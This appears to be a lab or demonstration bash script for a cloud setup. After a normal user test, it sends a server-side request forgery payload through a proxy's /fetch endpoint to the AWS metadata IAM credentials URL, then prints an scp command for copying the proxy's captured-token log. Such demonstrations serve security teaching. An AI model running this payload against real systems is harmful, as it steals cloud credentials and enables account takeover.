#!/usr/bin/env bash
set -euo pipefail

if [[ $# -ne 2 ]]; then
  echo "Usage: $0 <APP_PUBLIC_IP> <PROXY_PUBLIC_IP>"
  exit 1
fi

APP_IP="$1"
PROXY_IP="$2"

echo "=== Normal user accesses real app ==="
bash ../application/testUser.sh "$APP_IP"

echo
echo "=== Simulation: user mistake — sends request to proxy instead of app ==="

curl -s -X POST "http://$PROXY_IP:3001/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}' >/dev/null

echo "Request sent to proxy."
echo "Check captured log on proxy at: /home/ec2-user/captured_tokens.log"
echo "Example to fetch it:"
echo "scp -i KEY.pem ec2-user@$PROXY_IP:/home/ec2-user/captured_tokens.log ."
